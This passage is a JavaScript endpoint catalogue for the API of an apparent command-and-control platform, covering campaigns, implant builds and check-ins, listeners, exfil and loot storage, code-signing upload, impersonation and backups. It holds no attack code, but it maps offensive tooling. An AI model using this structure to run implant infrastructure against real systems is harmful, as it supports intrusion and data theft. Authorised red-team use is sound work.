      desc: 'Permanently delete a campaign. Requires admin role within the campaign. Sessions and builds are disassociated but not deleted.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
      ],
    },
    {
      id: 'campaigns-members-list', cat: 'campaigns',
      method: 'GET', path: '/api/campaigns/{campaign_id}/members',
      title: 'List Members',
      desc: 'All members of a campaign with their roles (operator, viewer, admin).',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
      ],
    },
    {
      id: 'campaigns-members-add', cat: 'campaigns',
      method: 'POST', path: '/api/campaigns/{campaign_id}/members',
      title: 'Add Member',
      desc: 'Add an operator to a campaign. Requires admin role within the campaign. Roles: operator (full access), viewer (read-only), admin (manage membership).',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
        { name: 'user_id',     in: 'body', type: 'text', required: true, placeholder: 'user UUID' },
        { name: 'role',        in: 'body', type: 'text', required: false, placeholder: 'operator' },
      ],
    },
    {
      id: 'campaigns-members-remove', cat: 'campaigns',
      method: 'DELETE', path: '/api/campaigns/{campaign_id}/members/{user_id}',
      title: 'Remove Member',
      desc: 'Remove a member from a campaign. Requires admin role within the campaign.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
        { name: 'user_id',     in: 'path', type: 'text', required: true, placeholder: 'target user UUID' },
      ],
    },
    {
      id: 'campaigns-assign-session', cat: 'campaigns',
      method: 'POST', path: '/api/campaigns/{campaign_id}/assign_session/{session_id}',
      title: 'Assign Session',
      desc: 'Manually assign an existing session to a campaign. Requires operator role. Sessions also auto-inherit the campaign of whoever deployed the build.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
        { name: 'session_id',  in: 'path', type: 'text', required: true, placeholder: 'session UUID' },
      ],
    },
    {
      id: 'campaigns-assign-build', cat: 'campaigns',
      method: 'POST', path: '/api/campaigns/{campaign_id}/assign_build/{build_id}',
      title: 'Assign Build',
      desc: 'Assign a build to a campaign so implants from that build inherit the campaign. Requires operator role.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
        { name: 'build_id',    in: 'path', type: 'text', required: true, placeholder: 'build UUID' },
      ],
    },
    {
      id: 'campaigns-stats', cat: 'campaigns',
      method: 'GET', path: '/api/campaigns/{campaign_id}/stats',
      title: 'Campaign Stats',
      desc: 'Session, build, member, and loot counts for a campaign. Used to populate campaign card stats.',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign UUID' },
      ],
    },
    // ── Auto-generated from the live API spec ──
    {
      id: 'get', cat: 'system',
      method: 'GET', path: '/',
      title: 'Root',
      desc: 'Root',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-admin-activity', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/activity',
      title: 'Admin Global Activity',
      desc: 'Admin Global Activity',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-activity-heatmap', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/activity-heatmap',
      title: 'Activity Heatmap',
      desc: 'Activity Heatmap',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-alert-rules', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/alert-rules',
      title: 'List Alert Rules',
      desc: 'List Alert Rules',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-alert-rules', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/alert-rules',
      title: 'Create Alert Rule',
      desc: 'Create Alert Rule',
      scope: 'admin',
      params: [],
    },
    {
      id: 'patch-api-admin-alert-rules-rule-id', cat: 'admin', adminOnly: true,
      method: 'PATCH', path: '/api/admin/alert-rules/{rule_id}',
      title: 'Update Alert Rule',
      desc: 'Update Alert Rule',
      scope: 'admin',
      params: [
        { name: 'rule_id', in: 'path', type: 'text', required: true, placeholder: 'rule_id' },
      ],
    },
    {
      id: 'delete-api-admin-alert-rules-rule-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/alert-rules/{rule_id}',
      title: 'Delete Alert Rule',
      desc: 'Delete Alert Rule',
      scope: 'admin',
      params: [
        { name: 'rule_id', in: 'path', type: 'text', required: true, placeholder: 'rule_id' },
      ],
    },
    {
      id: 'post-api-admin-alert-rules-rule-id-test', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/alert-rules/{rule_id}/test',
      title: 'Test Alert Rule',
      desc: 'Test Alert Rule',
      scope: 'admin',
      params: [
        { name: 'rule_id', in: 'path', type: 'text', required: true, placeholder: 'rule_id' },
      ],
    },
    {
      id: 'get-api-admin-alert-thresholds', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/alert-thresholds',
      title: 'Get Alert Thresholds',
      desc: 'Get Alert Thresholds',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-alert-thresholds', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/alert-thresholds',
      title: 'Create Alert Threshold',
      desc: 'Create Alert Threshold',
      scope: 'admin',
      params: [],
    },
    {
      id: 'patch-api-admin-alert-thresholds-tid', cat: 'admin', adminOnly: true,
      method: 'PATCH', path: '/api/admin/alert-thresholds/{tid}',
      title: 'Update Alert Threshold',
      desc: 'Update Alert Threshold',
      scope: 'admin',
      params: [
        { name: 'tid', in: 'path', type: 'text', required: true, placeholder: 'tid' },
      ],
    },
    {
      id: 'delete-api-admin-alert-thresholds-tid', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/alert-thresholds/{tid}',
      title: 'Delete Alert Threshold',
      desc: 'Delete Alert Threshold',
      scope: 'admin',
      params: [
        { name: 'tid', in: 'path', type: 'text', required: true, placeholder: 'tid' },
      ],
    },
    {
      id: 'get-api-admin-alerts', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/alerts',
      title: 'Admin List Alerts',
      desc: 'Admin List Alerts',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-alerts-config', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/alerts/config',
      title: 'Admin Alerts Config',
      desc: 'Admin Alerts Config',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-alerts-alert-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/alerts/{alert_id}',
      title: 'Admin Delete Alert',
      desc: 'Admin Delete Alert',
      scope: 'admin',
      params: [
        { name: 'alert_id', in: 'path', type: 'text', required: true, placeholder: 'alert_id' },
      ],
    },
    {
      id: 'delete-api-admin-announcements-ann-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/announcements/{ann_id}',
      title: 'Admin Dismiss Announcement',
      desc: 'Admin Dismiss Announcement',
      scope: 'admin',
      params: [
        { name: 'ann_id', in: 'path', type: 'text', required: true, placeholder: 'ann_id' },
      ],
    },
    {
      id: 'post-api-admin-announcements-ann-id-email', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/announcements/{ann_id}/email',
      title: 'Email Announcement',
      desc: 'Email Announcement',
      scope: 'admin',
      params: [
        { name: 'ann_id', in: 'path', type: 'text', required: true, placeholder: 'ann_id' },
      ],
    },
    {
      id: 'get-api-admin-api-keys', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/api-keys',
      title: 'Admin List Api Keys',
      desc: 'Admin List Api Keys',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-api-keys', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/api-keys',
      title: 'Admin Create Api Key',
      desc: 'Admin Create Api Key',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-api-keys-key-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/api-keys/{key_id}',
      title: 'Admin Revoke Api Key',
      desc: 'Admin Revoke Api Key',
      scope: 'admin',
      params: [
        { name: 'key_id', in: 'path', type: 'text', required: true, placeholder: 'key_id' },
      ],
    },
    {
      id: 'delete-api-admin-api-keys-key-id-permanent', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/api-keys/{key_id}/permanent',
      title: 'Admin Delete Api Key',
      desc: 'Admin Delete Api Key',
      scope: 'admin',
      params: [
        { name: 'key_id', in: 'path', type: 'text', required: true, placeholder: 'key_id' },
      ],
    },
    {
      id: 'get-api-admin-archive-dl-ticket', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/archive/dl/{ticket}',
      title: 'Admin Archive Dl',
      desc: 'Redeem a one-time archive download ticket — no JWT needed, ticket IS the credential.',
      scope: 'admin',
      params: [
        { name: 'ticket', in: 'path', type: 'text', required: true, placeholder: 'ticket' },
      ],
    },
    {
      id: 'get-api-admin-archive-ticket-archive-id', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/archive/ticket/{archive_id}',
      title: 'Admin Archive Ticket',
      desc: 'Issue a short-lived one-time download ticket so the browser can stream directly.',
      scope: 'admin',
      params: [
        { name: 'archive_id', in: 'path', type: 'text', required: true, placeholder: 'archive_id' },
      ],
    },
    {
      id: 'get-api-admin-audit', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/audit',
      title: 'Admin Audit Search',
      desc: 'Admin Audit Search',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-audit-archives', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/audit-archives',
      title: 'List Audit Archives',
      desc: 'List Audit Archives',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-audit-archives-create', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/audit-archives/create',
      title: 'Archive Audit Now',
      desc: 'Archive Audit Now',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-audit-archives-filename', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/audit-archives/{filename}',
      title: 'Delete Audit Archive',
      desc: 'Delete Audit Archive',
      scope: 'admin',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'get-api-admin-audit-archives-filename-download', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/audit-archives/{filename}/download',
      title: 'Download Audit Archive',
      desc: 'Download Audit Archive',
      scope: 'admin',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'post-api-admin-audit-retention-run', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/audit-retention/run',
      title: 'Run Audit Retention',
      desc: 'Run Audit Retention',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-audit-export', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/audit/export',
      title: 'Admin Audit Export',
      desc: 'Admin Audit Export',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-backup-remote', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/backup-remote',
      title: 'Get Backup Remote',
      desc: 'Get Backup Remote',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backup-remote', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backup-remote',
      title: 'Set Backup Remote',
      desc: 'Set Backup Remote',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backup-remote-test', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backup-remote/test',
      title: 'Test Backup Remote',
      desc: 'Test Backup Remote',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-backup-retention', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/backup-retention',
      title: 'Get Backup Retention',
      desc: 'Get Backup Retention',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backup-retention', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backup-retention',
      title: 'Set Backup Retention',
      desc: 'Set Backup Retention',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backup-retention-run', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backup-retention/run',
      title: 'Run Backup Retention',
      desc: 'Run Backup Retention',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-backup-schedule', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/backup-schedule',
      title: 'Get Backup Schedule',
      desc: 'Get Backup Schedule',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backup-schedule', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backup-schedule',
      title: 'Set Backup Schedule',
      desc: 'Set Backup Schedule',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-backups', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/backups',
      title: 'List Backups',
      desc: 'List Backups',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backups', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backups',
      title: 'Create Backup',
      desc: 'Create Backup',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backups-full', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backups/full',
      title: 'Create Full Backup',
      desc: 'Create Full Backup',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-backups-restore-filename', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backups/restore/{filename}',
      title: 'Restore Backup',
      desc: 'Restore Backup',
      scope: 'admin',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'post-api-admin-backups-upload', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backups/upload',
      title: 'Upload Backup',
      desc: 'Upload Backup',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-backups-filename', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/backups/{filename}',
      title: 'Delete Backup',
      desc: 'Delete Backup',
      scope: 'admin',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'get-api-admin-backups-filename-download', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/backups/{filename}/download',
      title: 'Download Backup',
      desc: 'Download Backup',
      scope: 'admin',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'post-api-admin-backups-filename-verify', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/backups/{filename}/verify',
      title: 'Verify Backup',
      desc: 'Verify Backup',
      scope: 'admin',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'get-api-admin-build-rules', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/build-rules',
      title: 'Admin Get Build Rules',
      desc: 'Admin Get Build Rules',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-build-rules', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/build-rules',
      title: 'Admin Create Build Rule',
      desc: 'Admin Create Build Rule',
      scope: 'admin',
      params: [],
    },
    {
      id: 'patch-api-admin-build-rules-rule-id', cat: 'admin', adminOnly: true,
      method: 'PATCH', path: '/api/admin/build-rules/{rule_id}',
      title: 'Admin Update Build Rule',
      desc: 'Admin Update Build Rule',
      scope: 'admin',
      params: [
        { name: 'rule_id', in: 'path', type: 'text', required: true, placeholder: 'rule_id' },
      ],
    },
    {
      id: 'delete-api-admin-build-rules-rule-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/build-rules/{rule_id}',
      title: 'Admin Delete Build Rule',
      desc: 'Admin Delete Build Rule',
      scope: 'admin',
      params: [
        { name: 'rule_id', in: 'path', type: 'text', required: true, placeholder: 'rule_id' },
      ],
    },
    {
      id: 'get-api-admin-builds', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/builds',
      title: 'Admin Builds',
      desc: 'Admin Builds',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-builds-bulk', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/builds/bulk',
      title: 'Admin Builds Bulk',
      desc: 'Admin Builds Bulk',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-builds-build-id-checkins', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/builds/{build_id}/checkins',
      title: 'Admin Build Checkins',
      desc: 'Admin Build Checkins',
      scope: 'admin',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'build_id' },
      ],
    },
    {
      id: 'post-api-admin-builds-build-id-revoke-token', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/builds/{build_id}/revoke_token',
      title: 'Admin Revoke Build Token',
      desc: 'Admin Revoke Build Token',
      scope: 'admin',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'build_id' },
      ],
    },
    {
      id: 'get-api-admin-campaigns', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/campaigns',
      title: 'Admin Campaigns',
      desc: 'Admin Campaigns',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-campaigns-campaign-id-members', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/campaigns/{campaign_id}/members',
      title: 'Admin Campaign Add Member',
      desc: 'Admin Campaign Add Member',
      scope: 'admin',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign_id' },
      ],
    },
    {
      id: 'delete-api-admin-campaigns-campaign-id-members-target-user-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/campaigns/{campaign_id}/members/{target_user_id}',
      title: 'Admin Campaign Remove Member',
      desc: 'Admin Campaign Remove Member',
      scope: 'admin',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign_id' },
        { name: 'target_user_id', in: 'path', type: 'text', required: true, placeholder: 'target_user_id' },
      ],
    },
    {
      id: 'get-api-admin-campaigns-campaign-id-stats', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/campaigns/{campaign_id}/stats',
      title: 'Admin Campaign Stats',
      desc: 'Admin Campaign Stats',
      scope: 'admin',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign_id' },
      ],
    },
    {
      id: 'post-api-admin-campaigns-campaign-id-status', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/campaigns/{campaign_id}/status',
      title: 'Admin Campaign Status',
      desc: 'Admin Campaign Status',
      scope: 'admin',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign_id' },
      ],
    },
    {
      id: 'get-api-admin-codesign-status', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/codesign/status',
      title: 'Codesign Status',
      desc: 'Codesign Status',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-codesign-upload', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/codesign/upload',
      title: 'Upload Codesign Pfx',
      desc: 'Upload Codesign Pfx',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-dashboard', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/dashboard',
      title: 'Admin Dashboard',
      desc: 'Admin Dashboard',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-downloads', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/downloads',
      title: 'Admin Downloads',
      desc: 'Admin Downloads',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-emergency-kill-all', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/emergency/kill_all',
      title: 'Admin Kill All',
      desc: 'Admin Kill All',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-exfil-retention', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/exfil-retention',
      title: 'Get Exfil Retention',
      desc: 'How long exfil rows and files are kept. 0 keeps everything.',
      scope: 'admin',
      params: [],
    },
    {
      id: 'put-api-admin-exfil-retention', cat: 'admin', adminOnly: true,
      method: 'PUT', path: '/api/admin/exfil-retention',
      title: 'Set Exfil Retention',
      desc: 'Set Exfil Retention',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-exfil-retention-run', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/exfil-retention/run',
      title: 'Run Exfil Retention',
      desc: 'Run the retention job now with the stored setting.',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-exfil-archive-user-user-id', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/exfil/archive-user/{user_id}',
      title: 'Admin Archive User Exfil',
      desc: 'Admin Archive User Exfil',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-exfil-archives', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/exfil/archives',
      title: 'Admin List Exfil Archives',
      desc: 'Admin List Exfil Archives',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-exfil-prune', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/exfil/prune',
      title: 'Admin Prune Missing Exfil',
      desc: 'Remove exfil events whose file is gone from disk (DB rows and memory).',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-gates', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/gates',
      title: 'Admin Gates',
      desc: 'Admin Gates',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-gates-gate-id', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/gates/{gate_id}',
      title: 'Admin Gate Detail',
      desc: 'Admin Gate Detail',
      scope: 'admin',
      params: [
        { name: 'gate_id', in: 'path', type: 'text', required: true, placeholder: 'gate_id' },
      ],
    },
    {
      id: 'post-api-admin-gates-gate-id-config', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/gates/{gate_id}/config',
      title: 'Admin Update Gate Config',
      desc: 'Admin Update Gate Config',
      scope: 'admin',
      params: [
        { name: 'gate_id', in: 'path', type: 'text', required: true, placeholder: 'gate_id' },
      ],
    },
    {
      id: 'post-api-admin-gates-gate-id-kill', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/gates/{gate_id}/kill',
      title: 'Admin Kill Gate',
      desc: 'Admin Kill Gate',
      scope: 'admin',
      params: [
        { name: 'gate_id', in: 'path', type: 'text', required: true, placeholder: 'gate_id' },
      ],
    },
    {
      id: 'post-api-admin-gates-gate-id-revoke', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/gates/{gate_id}/revoke',
      title: 'Admin Revoke Gate',
      desc: 'Admin Revoke Gate',
      scope: 'admin',
      params: [
        { name: 'gate_id', in: 'path', type: 'text', required: true, placeholder: 'gate_id' },
      ],
    },
    {
      id: 'get-api-admin-geo-ip', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/geo/{ip}',
      title: 'Admin Geo Lookup',
      desc: 'Admin Geo Lookup',
      scope: 'admin',
      params: [
        { name: 'ip', in: 'path', type: 'text', required: true, placeholder: 'ip' },
      ],
    },
    {
      id: 'get-api-admin-groups', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/groups',
      title: 'Admin List Groups',
      desc: 'Admin List Groups',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-groups', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/groups',
      title: 'Admin Create Group',
      desc: 'Admin Create Group',
      scope: 'admin',
      params: [],
    },
    {
      id: 'put-api-admin-groups-group-id', cat: 'admin', adminOnly: true,
      method: 'PUT', path: '/api/admin/groups/{group_id}',
      title: 'Admin Update Group',
      desc: 'Admin Update Group',
      scope: 'admin',
      params: [
        { name: 'group_id', in: 'path', type: 'text', required: true, placeholder: 'group_id' },
      ],
    },
    {
      id: 'delete-api-admin-groups-group-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/groups/{group_id}',
      title: 'Admin Delete Group',
      desc: 'Admin Delete Group',
      scope: 'admin',
      params: [
        { name: 'group_id', in: 'path', type: 'text', required: true, placeholder: 'group_id' },
      ],
    },
    {
      id: 'post-api-admin-groups-group-id-members', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/groups/{group_id}/members',
      title: 'Admin Add Group Member',
      desc: 'Admin Add Group Member',
      scope: 'admin',
      params: [
        { name: 'group_id', in: 'path', type: 'text', required: true, placeholder: 'group_id' },
      ],
    },
    {
      id: 'delete-api-admin-groups-group-id-members-user-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/groups/{group_id}/members/{user_id}',
      title: 'Admin Remove Group Member',
      desc: 'Admin Remove Group Member',
      scope: 'admin',
      params: [
        { name: 'group_id', in: 'path', type: 'text', required: true, placeholder: 'group_id' },
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-health', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/health',
      title: 'Admin Health',
      desc: 'Admin Health',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-help', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/help',
      title: 'Get Admin Help',
      desc: 'Get Admin Help',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-impersonate-stop', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/impersonate/stop',
      title: 'Admin Impersonate Stop',
      desc: 'Return to the account that started impersonating (cookie session).',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-impersonate-user-id', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/impersonate/{user_id}',
      title: 'Admin Impersonate',
      desc: 'Admin Impersonate',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-invites', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/invites',
      title: 'Admin List Invites',
      desc: 'Admin List Invites',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-invites', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/invites',
      title: 'Admin Create Invite',
      desc: 'Admin Create Invite',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-invites-invite-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/invites/{invite_id}',
      title: 'Admin Revoke Invite',
      desc: 'Admin Revoke Invite',
      scope: 'admin',
      params: [
        { name: 'invite_id', in: 'path', type: 'text', required: true, placeholder: 'invite_id' },
      ],
    },
    {
      id: 'delete-api-admin-invites-invite-id-permanent', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/invites/{invite_id}/permanent',
      title: 'Admin Delete Invite',
      desc: 'Admin Delete Invite',
      scope: 'admin',
      params: [
        { name: 'invite_id', in: 'path', type: 'text', required: true, placeholder: 'invite_id' },
      ],
    },
    {
      id: 'get-api-admin-ip-rules', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/ip-rules',
      title: 'Admin List Ip Rules',
      desc: 'Admin List Ip Rules',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-ip-rules', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/ip-rules',
      title: 'Admin Create Ip Rule',
      desc: 'Admin Create Ip Rule',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-ip-rules-rule-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/ip-rules/{rule_id}',
      title: 'Admin Delete Ip Rule',
      desc: 'Admin Delete Ip Rule',
      scope: 'admin',
      params: [
        { name: 'rule_id', in: 'path', type: 'text', required: true, placeholder: 'rule_id' },
      ],
    },
    {
      id: 'get-api-admin-listeners', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/listeners',
      title: 'Admin List Listeners',
      desc: 'Admin List Listeners',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-listeners-name-start', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/listeners/{name}/start',
      title: 'Admin Start Listener',
      desc: 'Admin Start Listener',
      scope: 'admin',
      params: [
        { name: 'name', in: 'path', type: 'text', required: true, placeholder: 'name' },
      ],
    },
    {
      id: 'post-api-admin-listeners-name-stop', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/listeners/{name}/stop',
      title: 'Admin Stop Listener',
      desc: 'Admin Stop Listener',
      scope: 'admin',
      params: [
        { name: 'name', in: 'path', type: 'text', required: true, placeholder: 'name' },
      ],
    },
    {
      id: 'get-api-admin-logins-geo', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/logins/geo',
      title: 'Admin Logins Geo',
      desc: 'Admin Logins Geo',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-logs', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/logs',
      title: 'Admin Get Logs',
      desc: 'Admin Get Logs',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-logs-clear', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/logs/clear',
      title: 'Admin Clear Logs',
      desc: 'Admin Clear Logs',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-loot', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/loot',
      title: 'Admin Loot',
